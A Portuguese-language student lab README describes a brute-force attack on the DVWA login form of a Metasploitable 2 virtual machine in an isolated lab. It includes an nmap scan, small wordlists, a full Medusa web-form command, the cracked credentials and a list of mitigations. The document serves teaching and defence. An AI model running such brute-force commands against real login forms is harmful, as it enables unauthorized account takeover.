# 🛡️ Simulação de Ataque de Força Bruta com Medusa — Kali Linux

Projeto prático desenvolvido como parte do desafio de Cibersegurança (Santander/DIO), com o objetivo de simular ataques de força bruta em ambiente controlado e propor medidas de mitigação.

## 🎯 Objetivo

Demonstrar, em ambiente de laboratório isolado, como funciona um ataque de força bruta contra um formulário de login web (DVWA), utilizando a ferramenta Medusa no Kali Linux, e reconhecer vulnerabilidades comuns associadas a esse tipo de ataque.

## 🧪 Ambiente de Testes

| Máquina | Função | IP |
|---|---|---|
| Kali Linux | Atacante | — |
| Metasploitable 2 | Alvo vulnerável (DVWA) | 192.168.122.182 |

- Virtualização: VirtualBox (com Boxes)
- Rede: Host-only / rede interna, isolando o laboratório da internet
- Alvo: DVWA (Damn Vulnerable Web Application) rodando no Metasploitable 2

## 🔍 Reconhecimento (Nmap)

Antes do ataque, foi feito um escaneamento de portas e serviços para identificar o que estava exposto no alvo:

```bash
ping -c 4 192.168.122.182
nmap -sV -p 21,22,80,445,139 192.168.122.182
```

**Resultado:**

![Nmap scan](images/nmap_kali.png)

| Porta | Serviço | Versão |
|---|---|---|
| 21 | FTP | vsftpd 2.3.4 |
| 22 | SSH | OpenSSH 4.7p1 |
| 80 | HTTP | Apache 2.2.8 (DVWA) |
| 139/445 | SMB | Samba 3.X–4.X |

## 📋 Wordlists

Wordlists simples, criadas para fins didáticos (usuários e senhas comuns):

**`wordlists/users.txt`**

user
msfadmin
admin
root
teste123


**`wordlists/pass.txt`**

123456
password
qwerty
msfadmin
Senha12345.


## ⚔️ Ataque de Força Bruta — Formulário Web (DVWA)

Comando utilizado com o Medusa, usando o módulo `web-form` para automatizar tentativas de login no DVWA:

```bash
medusa -h 192.168.122.182 -U wordlists/users.txt -P wordlists/pass.txt -M web-form \
  -m FORM:/dvwa/login.php \
  -m FORM-DATA:"post?username=^USER^&password=^PASS^&Login=Login" \
  -m DENY-SIGNAL:"Login failed" \
  -t 50
```

**Explicação dos parâmetros:**
- `-h` → host alvo
- `-U` / `-P` → wordlists de usuários e senhas
- `-M web-form` → módulo de ataque para formulários web
- `-m FORM` → caminho do formulário de login
- `-m FORM-DATA` → estrutura dos campos enviados via POST
- `-m DENY-SIGNAL` → texto que indica falha de login para que Medusa saiba quando errou
- `-t 50` → número de threads simultâneas

**Resultado:**

![Ataque Medusa](images/medusa.png)

## ✅ Resultado da Simulação
Conforme fui rodando o comando do medusa diversas vezes, assim como visto na aula conseguiu encontrar o login do DVWA, como:

usuário: admin

senha:   password

## 🛡️ Recomendações de Mitigação

- **Bloqueio por tentativas (rate limiting)**: limitar o número de tentativas de login por IP/usuário em um intervalo de tempo
- **CAPTCHA**: adicionar verificação humana após algumas tentativas falhas
- **Políticas de senha forte**: exigir senhas complexas, dificultando ataques de dicionário
- **Autenticação multifator (MFA)**: adicionar uma segunda camada de verificação
- **Monitoramento e alertas**: logs de tentativas de login falhas, com alertas para múltiplas falhas
- **Lockout de conta**: bloquear temporariamente a conta após X tentativas malsucedidas
- **Firewall/IPS**: detectar e bloquear padrões de tráfego característicos de força bruta


## 🧰 Ferramentas Utilizadas

- [Kali Linux](https://www.kali.org/)
- [Medusa](http://www.foofus.net/jmk/medusa/medusa.html)
- [Nmap](https://nmap.org/)
- [Metasploitable 2](https://sourceforge.net/projects/metasploitable/)
- [DVWA](http://www.dvwa.co.uk/)
